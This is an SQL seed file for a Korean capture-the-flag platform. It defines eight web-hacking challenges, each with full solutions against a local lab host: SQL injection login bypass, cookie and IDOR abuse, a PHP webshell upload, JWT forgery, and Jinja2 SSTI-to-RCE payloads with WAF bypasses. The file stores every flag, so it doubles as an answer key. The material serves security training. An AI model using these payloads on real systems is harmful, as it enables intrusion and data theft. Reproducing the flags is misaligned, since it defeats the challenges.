SET client_encoding = 'UTF8';

INSERT INTO challenges (title, description, category, points, flag, is_visible, author_id, min_points, decay_per_minute) VALUES

(
  '[WEB-01] 로봇의 비밀',
  E'## 난이도: Easy\n\n어떤 웹사이트가 있습니다.\n크롤러와 검색엔진에게만 알려주는 "숨겨진 경로"를 찾아 플래그를 획득하세요.\n\n### 접속 정보\n```\nhttp://web.kyctf.local:9001\n```\n\n### 힌트\n웹사이트는 크롤러 봇에게 어떤 경로를 방문하면 안 되는지 알려주는 파일을 갖고 있습니다.\n이 파일은 인터넷 표준으로, 모든 웹사이트의 루트에 위치합니다.\n\n### 풀이 방향\n1. 브라우저 또는 curl로 해당 표준 파일에 접근합니다.\n2. `Disallow:` 항목으로 열거된 경로들을 하나씩 방문합니다.\n3. 플래그가 담긴 페이지를 찾습니다.\n\n```bash\ncurl http://web.kyctf.local:9001/???  # 파일 이름을 맞추세요\n```\n\n### 추가 탐색\n숨겨진 경로를 찾았다면, 해당 페이지의 HTML 소스도 꼼꼼히 살펴보세요.\n주석(`<!-- -->`) 안에 추가 단서가 있을 수 있습니다.\n\n```bash\ncurl -s http://web.kyctf.local:9001/숨겨진경로 | grep -i flag\ncurl -s http://web.kyctf.local:9001/숨겨진경로 | grep "<!--"\n```\n\n**팁**: 웹 해킹의 첫걸음은 정보 수집(Reconnaissance)입니다.\n`robots.txt`, `sitemap.xml`, `.well-known/` 는 항상 가장 먼저 확인하세요.',
  'web', 50,
  'FLAG{r0b0ts_txt_d1s4ll0w_s3cr3t_p4th}',
  true, 137, 0, 0
),

(
  '[WEB-02] 소스를 보라',
  E'## 난이도: Easy\n\n평범해 보이는 웹페이지입니다.\n하지만 개발자가 무언가를 HTML 소스에 실수로 남겨뒀습니다.\n\n### 접속 정보\n```\nhttp://web.kyctf.local:9002\n```\n\n### 상황\n- 메인 페이지에는 아무것도 없어 보입니다.\n- 개발자 도구 또는 소스 보기를 활용하세요.\n\n### 풀이 방향\n\n**방법 1: 브라우저 소스 보기**\n- 페이지에서 `Ctrl+U` (Windows) / `Cmd+Option+U` (Mac)\n- `FLAG` 문자열 검색 (`Ctrl+F`)\n\n**방법 2: 개발자 도구**\n- `F12` → Elements 탭에서 주석 확인\n- Console 탭: `document.documentElement.innerHTML` 출력\n\n**방법 3: curl**\n```bash\ncurl -s http://web.kyctf.local:9002/ | grep -i flag\ncurl -s http://web.kyctf.local:9002/ | grep "<!--"\n```\n\n**방법 4: JS 파일 확인**\n```bash\n# HTML에서 참조하는 JS 파일 목록 추출\ncurl -s http://web.kyctf.local:9002/ | grep -oP ''src="[^"]+\\.js"''\n# 각 JS 파일 내용 확인\ncurl -s http://web.kyctf.local:9002/static/app.js\n```\n\n### 여러 위치를 확인하세요\n```\n- HTML 주석: <!-- ... -->\n- <meta> 태그의 content 속성\n- JS 파일 내 하드코딩된 문자열\n- CSS 파일 내 주석\n- /static/, /assets/, /js/, /css/ 디렉토리\n```\n\n**팁**: 실제 버그바운티에서도 소스 코드에 API 키, 내부 URL 등이\n노출되는 사례가 빈번합니다. 항상 소스를 먼저 확인하는 습관을 들이세요.',
  'web', 100,
  'FLAG{html_s0urc3_c0mm3nt_d3v_l3ft_s3cr3t}',
  true, 137, 0, 0
),

(
  '[WEB-03] 쿠키 조작',
  E'## 난이도: Easy\n\n로그인 없이 관리자 페이지에 접근하세요.\n서버는 쿠키 값만으로 권한을 판단합니다.\n\n### 접속 정보\n```\nhttp://web.kyctf.local:9003\n```\n\n### 상황\n- 메인 페이지 접속 시 `role=guest` 쿠키가 자동으로 설정됩니다.\n- `/admin` 페이지는 `role=admin` 쿠키가 있을 때만 접근 가능합니다.\n- 서버는 쿠키 서명/검증을 하지 않습니다.\n\n### 풀이 방법 A: curl\n```bash\n# 1. 먼저 메인 페이지 접속해 쿠키 확인\ncurl -v http://web.kyctf.local:9003/ 2>&1 | grep "Set-Cookie"\n\n# 2. role=admin 으로 변경해서 /admin 접근\ncurl -b "role=admin" http://web.kyctf.local:9003/admin\n```\n\n### 풀이 방법 B: 브라우저 개발자 도구\n1. `F12` → Application 탭 (Chrome) 또는 Storage 탭 (Firefox)\n2. Cookies → 사이트 선택\n3. `role` 쿠키 값을 `guest` → `admin` 으로 수정\n4. `/admin` 페이지 새로고침\n\n### 풀이 방법 C: Python\n```python\nimport requests\n\n# guest로 접속\nr = requests.get("http://web.kyctf.local:9003/")\nprint("쿠키:", r.cookies.get_dict())\n\n# role=admin 쿠키로 admin 접근\nr2 = requests.get("http://web.kyctf.local:9003/admin",\n                  cookies={"role": "admin"})\nprint(r2.text)\n```\n\n### 다른 값도 시도해보세요\n```\nrole=administrator\nrole=superuser\nisAdmin=true\nloggedIn=1\nuser=admin\n```\n\n**실제 보안**: 세션 토큰, JWT, HMAC 서명 쿠키를 사용해야 합니다.\n클라이언트가 수정할 수 있는 값은 절대 신뢰하면 안 됩니다.',
  'web', 150,
  'FLAG{c00k13_r0l3_4dm1n_cl13nt_s1d3_4uth}',
  true, 137, 0, 0
),

(
  '[WEB-04] SQL 인젝션 — 로그인 우회',
  E'## 난이도: Easy\n\n로그인 폼이 있는 웹사이트입니다.\nSQL 인젝션으로 비밀번호 없이 admin 계정으로 로그인해 플래그를 획득하세요.\n\n### 접속 정보\n```\nhttp://web.kyctf.local:9004\n```\n\n### 배경: SQL 인젝션이란?\n서버 내부 쿼리:\n```sql\nSELECT * FROM users\nWHERE username = ''[입력]'' AND password = ''[입력]'';\n```\n입력값을 검증하지 않으면 SQL 문법을 직접 주입할 수 있습니다.\n\n### 공격 페이로드\n**username 필드에 입력:**\n```\nadmin'' --\n```\n실행되는 쿼리:\n```sql\nSELECT * FROM users WHERE username = ''admin'' --'' AND password = ''...''\n```\n`--` 이후가 주석 처리되어 password 조건이 무시됩니다.\n\n### 시도해볼 페이로드\n```\nadmin'' --\nadmin'' #\n'' OR 1=1 --\n'' OR ''1''=''1\nadmin''/*\n```\n\n### curl로 시도\n```bash\ncurl -s -X POST http://web.kyctf.local:9004/login \\\n  --data-urlencode "username=admin'' -- " \\\n  --data-urlencode "password=anything" \\\n  -c cookies.txt -L | grep -i flag\n```\n\n### Python 자동화\n```python\nimport requests, re\n\nurl = "http://web.kyctf.local:9004/login"\npayloads = [\n    ("admin'' -- ",       "x"),\n    ("admin'' #",          "x"),\n    ("'' OR 1=1 -- ",      "x"),\n    ("'' OR ''1''=''1",    "x"),\n]\n\nfor user, pw in payloads:\n    r = requests.post(url, data={"username": user, "password": pw},\n                      allow_redirects=True)\n    m = re.search(r"FLAG\\{[^}]+\\}", r.text)\n    if m:\n        print(f"[+] {user!r} → {m.group()}")\n        break\n    else:\n        print(f"[-] {user!r} → {r.status_code}")\n```\n\n**팁**: 로그인 성공 후 `/dashboard` 또는 리다이렉트된 페이지에 플래그가 있습니다.',
  'web', 200,
  'FLAG{sql_1nj3ct10n_4uth_byp4ss_4dm1n_l0g1n}',
  true, 137, 0, 0
),

(
  '[WEB-05] IDOR — 남의 정보',
  E'## 난이도: Medium\n\n회원 프로필 조회 서비스입니다.\n자신의 계정으로 로그인한 뒤, 다른 사용자의 비공개 정보에 접근해 플래그를 찾으세요.\n\n### 접속 정보\n```\nhttp://web.kyctf.local:9005\n```\n\n### 계정 정보 (테스트 계정)\n```\nID: testuser / PW: test1234\n```\n\n### 상황\n- 로그인 후 `/profile?id=본인ID` 에서 프로필을 볼 수 있습니다.\n- `admin` 사용자(id=1)의 프로필에 플래그가 있습니다.\n- 서버는 로그인 여부만 검사하고 **요청한 id가 본인인지 확인하지 않습니다**.\n\n### 배경: IDOR (Insecure Direct Object Reference)\n```\n정상: GET /profile?id=자신의ID    → 본인 프로필\n공격: GET /profile?id=1          → admin 프로필 (권한 없이 접근!)\n```\n\n### 풀이\n```bash\n# 로그인\ncurl -s -X POST http://web.kyctf.local:9005/login \\\n  -d "username=testuser&password=test1234" \\\n  -c cookie.txt -L\n\n# id=1 (admin) 프로필 접근\ncurl -s "http://web.kyctf.local:9005/profile?id=1" \\\n  -b cookie.txt | grep -i flag\n```\n\n### Python 자동화\n```python\nimport requests, re\n\ns = requests.Session()\ns.post("http://web.kyctf.local:9005/login",\n       data={"username": "testuser", "password": "test1234"})\n\nfor uid in range(1, 30):\n    r = s.get(f"http://web.kyctf.local:9005/profile?id={uid}")\n    m = re.search(r"FLAG\\{[^}]+\\}", r.text)\n    if m:\n        print(f"id={uid} → {m.group()}")\n        break\n    if r.status_code == 200:\n        print(f"id={uid} → 정상 응답 ({len(r.text)}bytes)")\n```\n\n### 변형 패턴\nIDOR는 숫자 ID 외에도 다양한 형태로 나타납니다:\n```\n/api/user/1/secret        # 경로 파라미터\n/download?file=user_1.pdf # 파일명\n/order?ref=ORD-0001       # 참조 번호\n```\n\n**팁**: API 응답이 JSON이면 `r.json()` 으로 파싱하고\n`r.text` 에서 `FLAG` 키워드 검색이 안 될 때는 전체 응답을 출력해보세요.',
  'web', 300,
  'FLAG{1d0r_4dm1n_pr0f1l3_1d_1_d1r3ct_4cc3ss}',
  true, 137, 0, 0
),

(
  '[WEB-06] 파일 업로드 우회',
  E'## 난이도: Medium\n\n이미지 업로드 기능이 있는 서비스입니다.\n파일 업로드 검증을 우회해 웹쉘을 업로드하고 플래그를 읽으세요.\n\n### 접속 정보\n```\nhttp://web.kyctf.local:9006\n```\n\n### 상황\n- `/upload` 에서 파일을 업로드할 수 있습니다.\n- 서버는 Content-Type이 `image/jpeg` 또는 `image/png` 인 파일만 허용합니다.\n- 업로드된 파일은 `/uploads/파일명` 으로 접근 가능합니다.\n- 플래그는 `/flag.txt` 에 있습니다.\n\n### 배경: 파일 업로드 취약점\n서버가 Content-Type 헤더만 검사하고 실제 파일 내용은 검사하지 않을 경우,\nContent-Type을 변조해 PHP/JSP/Python 웹쉘을 업로드할 수 있습니다.\n\n### Step 1: 정상 업로드 요청 확인\n```bash\ncurl -s -X POST http://web.kyctf.local:9006/upload \\\n  -F "file=@test.jpg;type=image/jpeg"\n```\n\n### Step 2: 웹쉘 작성\n```bash\n# PHP 웹쉘 (1줄)\necho ''<?php system($_GET["cmd"]); ?>'' > shell.php\n```\n\n### Step 3: Content-Type 속여서 업로드\n```bash\ncurl -s -X POST http://web.kyctf.local:9006/upload \\\n  -F "file=@shell.php;type=image/jpeg"\n```\n\n### Step 4: 웹쉘 실행\n```bash\n# id 명령 실행\ncurl "http://web.kyctf.local:9006/uploads/shell.php?cmd=id"\n\n# 플래그 읽기\ncurl "http://web.kyctf.local:9006/uploads/shell.php?cmd=cat+/flag.txt"\n\n# URL 인코딩 필요한 경우\ncurl --get --data-urlencode "cmd=cat /flag.txt" \\\n     "http://web.kyctf.local:9006/uploads/shell.php"\n```\n\n### Python 자동화\n```python\nimport requests\n\nurl_upload = "http://web.kyctf.local:9006/upload"\nurl_shell  = "http://web.kyctf.local:9006/uploads/shell.php"\n\nshell_code = b"<?php system($_GET[''cmd'']); ?>"\n\n# 업로드 (Content-Type 변조)\nr = requests.post(url_upload, files={\n    "file": ("shell.php", shell_code, "image/jpeg")\n})\nprint("업로드:", r.status_code, r.text)\n\n# 웹쉘 실행\nr2 = requests.get(url_shell, params={"cmd": "cat /flag.txt"})\nprint("실행 결과:", r2.text)\n```\n\n### 다른 우회 기법\n```\n# 확장자 필터가 있는 경우\nshell.php.jpg\nshell.php%00.jpg\nshell.pHp\nshell.php5\nshell.phtml\n\n# Magic bytes 검사를 우회하는 경우 (GIF 헤더 + PHP)\nGIF89a\n<?php system($_GET[''cmd'']); ?>\n```\n\n**팁**: 업로드 후 응답에서 저장된 파일명을 확인하세요.\n서버가 파일명을 UUID로 바꾸는 경우 응답 JSON에서 확인합니다.',
  'web', 400,
  'FLAG{f1l3_upl04d_byp4ss_c0nt3nt_typ3_w3bsh3ll}',
  true, 137, 0, 0
),

(
  '[WEB-07] JWT 알고리즘 혼용 공격',
  E'## 난이도: Hard\n\nJWT 인증을 사용하는 서비스입니다.\nJWT의 알고리즘 혼용 취약점을 이용해 관리자 토큰을 위조하고 플래그를 획득하세요.\n\n### 접속 정보\n```\nhttp://web.kyctf.local:9007\n```\n\n### 계정 정보\n```\nID: guest / PW: guestpass\n```\n\n### 배경: JWT 구조\n```\nheader.payload.signature\n```\n로그인 후 발급 토큰 예시:\n```\neyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9\n.eyJ1c2VybmFtZSI6Imd1ZXN0Iiwicm9sZSI6InVzZXIifQ\n.RSA서명\n```\n\n디코딩하면:\n```json\n{"alg":"RS256","typ":"JWT"}\n{"username":"guest","role":"user"}\n```\n\n### 취약점: RS256 → HS256 알고리즘 혼용\n서버가 RS256(비대칭) 을 사용할 때 **공개키**는 누구나 알 수 있습니다.\n서버 코드가 알고리즘을 토큰 헤더에서 읽어 처리하면:\n- 공격자가 `alg`를 `HS256`(대칭)으로 바꾸고\n- **서버의 공개키**로 HMAC 서명하면\n- 서버는 "공개키로 HMAC 검증" → 서명 일치!\n\n### Step 1: 공개키 획득\n```bash\ncurl http://web.kyctf.local:9007/.well-known/jwks.json\ncurl http://web.kyctf.local:9007/api/public-key\n```\n\n### Step 2: 토큰 위조 (Python)\n```python\nimport jwt, base64, json\n\n# 서버 공개키 (PEM 형식)\npublic_key = """-----BEGIN PUBLIC KEY-----\n여기에_서버_공개키\n-----END PUBLIC KEY-----"""\n\n# 페이로드 조작\npayload = {"username": "admin", "role": "admin"}\n\n# RS256 → HS256 으로 알고리즘 변경\n# 공개키를 HMAC 비밀키로 사용\nforged = jwt.encode(\n    payload,\n    public_key,\n    algorithm="HS256"\n)\nprint("위조 토큰:", forged)\n```\n\n### Step 3: 위조 토큰으로 /admin 접근\n```bash\ncurl -H "Authorization: Bearer 위조된_JWT" \\\n     http://web.kyctf.local:9007/admin\n\n# 또는 쿠키\ncurl -b "token=위조된_JWT" \\\n     http://web.kyctf.local:9007/admin\n```\n\n### 방법 2: alg=none 시도\n```python\nimport base64, json\n\ndef b64url(data: bytes) -> str:\n    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()\n\nheader  = b64url(json.dumps({"alg":"none","typ":"JWT"}).encode())\npayload = b64url(json.dumps({"username":"admin","role":"admin"}).encode())\ntoken = f"{header}.{payload}."   # 서명 비움\nprint(token)\n```\n\n**설치**: `pip install pyjwt cryptography`\n\n**팁**: [jwt.io](https://jwt.io) 에서 현재 토큰을 먼저 분석하세요.',
  'web', 600,
  'FLAG{jwt_rs256_hs256_4lg_c0nfus10n_publ1c_k3y}',
  true, 137, 0, 0
),

(
  '[WEB-08] SSTI → RCE',
  E'## 난이도: Insane\n\n이름을 입력하면 인삿말을 만들어주는 서비스입니다.\n서버 템플릿 인젝션(SSTI)을 이용해 원격 코드 실행(RCE)을 달성하고 플래그를 읽으세요.\n\n### 접속 정보\n```\nhttp://web.kyctf.local:9008\n```\n\n### 상황\n- `POST /greet` 의 `name` 파라미터가 Jinja2 템플릿 문자열로 직접 렌더링됩니다.\n- 플래그는 서버의 `/flag.txt` 에 있습니다.\n- WAF가 `_`, `os`, `import`, `''` (작은따옴표) 를 필터링합니다.\n\n### Step 1: SSTI 확인\n```bash\ncurl -X POST http://web.kyctf.local:9008/greet \\\n  -d "name={{7*7}}"\n# 응답에 49 포함 → SSTI 확인\n```\n\n### Step 2: 기본 페이로드 (WAF 없을 때)\n```\n{{lipsum.__globals__[\"os\"].popen(\"cat /flag.txt\").read()}}\n{{request.application.__globals__.__builtins__.__import__(\"os\").popen(\"id\").read()}}\n```\n\n### Step 3: WAF 우회 기법\n\n**언더스코어 우회 — attr() 필터 사용:**\n```\n{{lipsum|attr(\"\\x5f\\x5fglobals\\x5f\\x5f\")|attr(\"\\x5f\\x5fgetitem\\x5f\\x5f\")(\"os\")|attr(\"popen\")(\"id\")|attr(\"read\")()}}\n```\n\n**문자열 연결로 키워드 우회:**\n```\n{%set a=\"im\"%}{%set b=\"port\"%}{{(a+b)}}  → \"import\"\n```\n\n**request 객체 경유:**\n```\n{{request|attr(\"application\")|attr(\"\\x5f\\x5fglobals\\x5f\\x5f\")|attr(\"\\x5f\\x5fbuiltins\\x5f\\x5f\")|attr(\"\\x5f\\x5fgetitem\\x5f\\x5f\")(\"\\x5f\\x5fimport\\x5f\\x5f\")(\"os\")|attr(\"popen\")(\"cat /flag.txt\")|attr(\"read\")()}}\n```\n\n**작은따옴표 없이 문자열 만들기:**\n```\n{%set s=dict(cat=1)|first%}           → \"cat\"\n{%set sp=dict(x=1)|first|replace(\"x\",\" \")%}  → \" \"\n{%set p=dict(popen=1)|first%}         → \"popen\"\n{%set f=dict(flag=1)|first%}\n{%set p2=(s+sp+\"/flag.txt\")%}         → \"cat /flag.txt\"\n{{lipsum.__globals__[p]|attr(p)(p2)|attr(\"read\")()}}\n```\n\n### Python 자동화\n```python\nimport requests\n\nurl = "http://web.kyctf.local:9008/greet"\n\n# 단계별 테스트\npayloads = [\n    "{{7*7}}",   # SSTI 기초 확인\n    # 아래는 WAF 우회 페이로드\n    \"{%set a=\\\"cat /flag.txt\\\"%}{{lipsum|attr(\\\"\\\\x5f\\\\x5fglobals\\\\x5f\\\\x5f\\\")[\\\"os\\\"]|attr(\\\"popen\\\")(a)|attr(\\\"read\\\")()}}\",\n]\n\nfor p in payloads:\n    r = requests.post(url, data={"name": p})\n    print(f"페이로드: {p[:60]}...")\n    print(f"응답: {r.text[:200]}")\n    print()\n```\n\n### 유용한 참고\n- [PayloadsAllTheThings - SSTI](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection)\n- Jinja2 sandbox escape cheatsheet\n\n**팁**: WAF 에러 메시지를 잘 읽으면 어떤 키워드가 필터링되는지 알 수 있습니다.\n`\\x5f` = `_`, `\\x27` = `''` (16진수 이스케이프로 우회)',
  'web', 1000,
  'FLAG{sst1_j1nj42_w4f_byp4ss_rc3_r00t_0wn3d}',
  true, 137, 0, 0
);
